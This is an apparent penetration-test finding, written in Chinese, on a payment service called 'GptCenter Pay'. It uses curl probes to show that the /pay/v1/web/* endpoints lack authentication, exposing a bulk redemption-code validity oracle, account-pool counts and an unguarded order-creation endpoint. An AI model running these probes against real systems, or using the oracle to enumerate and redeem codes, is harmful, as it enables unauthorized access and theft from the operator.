# GptCenter Pay：:8090 与 443 品牌域名双入口同实例，/pay/v1/web/* 商户兑换族缺鉴权

## 结论

同一 Go 实例有两个入口：非标端口 `:8090` 直出，和 443 公网品牌域名（Caddy vhost 反代同后端）。

- `/api/v1/*`（管理面）鉴权严格：统一 Bearer 前置门，缺令牌一律 `code=10002`。
- `/pay/v1/pool-stats`（同前缀商户 API）也要 Bearer：`code=20006`。
- **`/pay/v1/web/*`（商户/兑换面）整族没有鉴权**：

| 端点 | 方法 | 免凭据结果 | 价值 |
|---|---|---|---|
| `/pay/v1/web/cdkey-check` | POST | 200，逐条回 `found/usable/used_up/used_count/total_uses/in_flight/remaining` | 兑换码有效性批量 oracle |
| `/pay/v1/web/available` | GET | 200，`{"available":135,"gopay":2,"momopay":133}` | 号池待命存量泄露 |
| `/pay/v1/web/create` | POST | 空体即到 Go validator，泄露 `webCreateReq.CDK/Platform` | 派单写入口无门 |
| `/pay/v1/web/status/{order_no}`、`/logs/{order_no}` | GET | 匿名可达 | 订单状态/日志查询面 |

## 0. 双入口同源判定（先做，别假设）

```bash
H=https://<PAY_HOST>          # 443 品牌域名入口
IP=<BACKEND_IP>
# a) 形态
dig +short <PAY_HOST> A
curl -sS -k --noproxy '*' -D - "$H/" -o root.html
#   期望 200 / 462B / via: 1.1 Caddy / alt-svc: h3=":443" / <title>GptCenter Pay</title>
md5sum root.html              # 与 :8090 根页逐字节相同

# b) 构建产物同 md5（强旁证）
curl -sS -k --noproxy '*' "$H/assets/index-<hash>.js" -o idx.js
md5sum idx.js                 # 与 :8090 缓存件相同

# c) 后端不校验 Host，可直接反证
curl -sS --noproxy '*' -H 'Host: <PAY_HOST>' "http://$IP:8090/" -o back.html
md5sum back.html

# d) 最强判据：同刻取两入口的动态响应，md5 一致 = 同池同实例
curl -sS -k --noproxy '*' "$H/pay/v1/web/available" -o a1.json
curl -sS -k --noproxy '*' "http://$IP:8090/pay/v1/web/available" -o a2.json
md5sum a1.json a2.json        # 两条 md5 必须相同，且池计数一致
```

只比构建 md5 只能说明「同源码/同构建」；**同刻动态响应 md5 相同**才证明「同实例、同池」。

## 1. 定基址（从 SPA bundle 静态取，不猜）

```bash
curl -sS --noproxy '*' "$H/" -o idx.html
# index-<hash>.js 引用的 request-<hash>.js 内：
#   en=_.create({baseURL:"",timeout:15e3})           → 同源相对路径
#   localStorage.getItem("token") → Authorization: Bearer ${t}   （仅 /api/v1 用）
# paySession-<hash>.js 内：/pay/v1/web/{create,cdkey-check,status/${order_no},available,logs/${order_no}}
```

## 2. 无文档面（别照抄别家产品的先验）

```bash
for p in /openapi.json /api/v1/docs /docs /swagger.json; do
  curl -sS -k --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}B %{content_type}\n" "$H$p"; done
```

本族返回全部 200 / 462B / `text/html` / md5 同根页 = SPA 回落，**没有** openapi/swagger 自曝。对照：某些同族 ac-checker 部署 `/api/v1/docs` 会匿名自曝蓝图，形态不同，实测为准。

## 3. 阳性对照：管理面鉴权在位

```bash
for p in settings auth/me 'cdkeys?limit=1' accounts 'dashboard/overview'; do
  curl -sS -k --noproxy '*' -w " [%{http_code} %{size_download}B]\n" "$H/api/v1/$p"; done
# 全部 200 / 45B / {"code":10002,"message":"缺少认证令牌"}
```

三种「第二通道」探测（判定必须逐字节比 body）：

```bash
curl -sS -k --noproxy '*' "$H/api/v1/auth/me" -H 'Authorization: Bearer zz_wrong_9f3a'
#   200 / 51B {"code":10002,"message":"令牌无效或已过期"}
curl -sS -k --noproxy '*' "$H/api/v1/auth/me" -H 'X-API-Key: zz_wrong_9f3a'
#   200 / 45B，与无令牌逐字节相同
curl -sS -k --noproxy '*' "$H/api/v1/auth/me" -H 'Authorization: Basic <base64>'
#   200 / 45B，与无令牌逐字节相同
```

⇒ **只有一条 Bearer 校验器**；X-API-Key / Basic 被直接忽略，不构成第二通道。别把「三种头都回 10002」误读成「多套鉴权都拒绝」。
另外 `/api/v1/auth/login`、`/api/v1/auth/init` 空体会穿透到 Go binding（`code=10001 用户名和密码不能为空`），属正常校验层，不是未授权。

## 4. 反证：同前缀商户 API 鉴权有效

```bash
curl -sS -k --noproxy '*' "$H/pay/v1/pool-stats"
# 200 / 106B {"code":20006,"message":"缺少 API Token，请在 Header 携带 Authorization: Bearer <token>"}
```

⇒ 缺失范围被精确限定在 `/pay/v1/web/*` 子族，是路由组级漏配，不是全站放行。

## 5. 主判据：免凭据 CDK 有效性 oracle

```bash
J='Content-Type: application/json'
curl -sS -k --noproxy '*' -X POST "$H/pay/v1/web/cdkey-check" -H "$J" \
  --data '{"text":"ZZ_PROBE_9F3A"}'
```

```json
{"code":0,"message":"ok","data":{"list":[{"code":"ZZ_PROBE_9F3A","found":false,"status":0,
 "used_count":0,"total_uses":0,"in_flight":0,"remaining":0,"usable":false,"used_up":false,
 "message":"不存在"}],"missing":1,"total":1,"usable":0,"used":0}}
```

单请求批量（换行分隔）同样成立，无 429 / 无 Retry-After：

```bash
curl -sS -k --noproxy '*' -X POST "$H/pay/v1/web/cdkey-check" -H "$J" \
  --data '{"text":"ZZ_PROBE_9F3A\nZZ_PROBE_9F3B\nZZ_PROBE_9F3C"}'
# 200 / 约 565B，list 三条，missing=3,total=3
```

## 6. 号池存量

```bash
curl -sS -k --noproxy '*' "$H/pay/v1/web/available"
# 200 / 74B / {"code":0,"message":"ok","data":{"available":135,"gopay":2,"momopay":133}}
```

数字随时刻变化，形态固定；跨入口同刻取两条比 md5 可同时完成「同实例证明」。

## 7. 写入口直达校验层（未提交真实参数）

```bash
curl -sS -k --noproxy '*' -X POST "$H/pay/v1/web/create" -H "$J" --data '{}'
# 200 / 223B
# {"code":10001,"message":"参数错误: Key: 'webCreateReq.CDK' Error:Field validation for 'CDK'
#  failed on the 'required' tag\nKey: 'webCreateReq.Platform' ..."}
```

`status` 查询面：

```bash
curl -sS -k --noproxy '*' "$H/pay/v1/web/status/ZZ-NOT-EXIST-9F3A"
# 200 / 42B {"code":10004,"message":"订单不存在"}
```

## 8. 对照：初始化口已关闭、登录口有限速（未取得后台会话）

```bash
curl -sS -k --noproxy '*' -X POST "$H/api/v1/auth/init" -H "$J" \
  --data '{"username":"zz_probe_9f3a","password":"Zz9f3a!Probe#2026"}'
# {"code":10003,"message":"管理员已存在，无法初始化"}

# 登录：前 5 发真校验 → {"code":10002,"message":"用户名或密码错误"}
#       第 6 发 → {"code":10007,"message":"登录失败次数过多，请稍后再试"}
# 注：10002 与 10007 文案不同，不构成用户名枚举差分
```

## 判据

1. 零凭据下 `cdkey-check` 返回**业务成功**（`code:0`）而非 401/403，且逐条给出多个字段 ⇒ handler 前没有鉴权中间件。
2. `available` 匿名返回真实号池计数 ⇒ 同一 `/pay/v1/web` 前缀确实整体漏挂，而非单接口。
3. `pool-stats` 要 Bearer、`/api/v1/*` 要 Bearer ⇒ 反证「不是全站放行」，是路由组级漏配。
4. 所有错误都包在 HTTP 200 里，必须读 body 的 `code`；只看状态码会全判错。
5. 双入口结论必须先做同源判定（同刻动态响应 md5），再决定是否把 :PORT 的结论搬到 443。

## 验证链路含义（不做越权验证）

拿到/猜到候选 CDK 后，无需任何账号即可先验真、验余量（`usable/remaining/in_flight`），再走 `/pay/v1/web/create` 兑现——即「兑换凭证获取」目标的前置 oracle。**授权边界内只提交自造串，禁止对真实 CDK 做字典枚举或批量凭据复用验证。**

## 常见失败

| 现象 | 原因 |
|---|---|
| 返回 SPA HTML / 404 | 打到前端 vhost 或错端口，未落到同源 API |
| 443 回别的站/别的 SPA | 该域名 vhost 指向不同后端，根页 md5 一比即出 |
| available 数字不同 | 池子变了（时间差），或并非同实例；同刻重采对照 |
| 连接重置 / TLS EOF | 走了平台 mitm 代理 |
| 把 `{}`→10001 当「已可利用」 | 只到 Go struct 校验层，兑现仍需有效 CDK 与 Platform |
| 换实例后字段消失 | 版本/构建不同，先重跑第 0 步从 bundle 取当前契约 |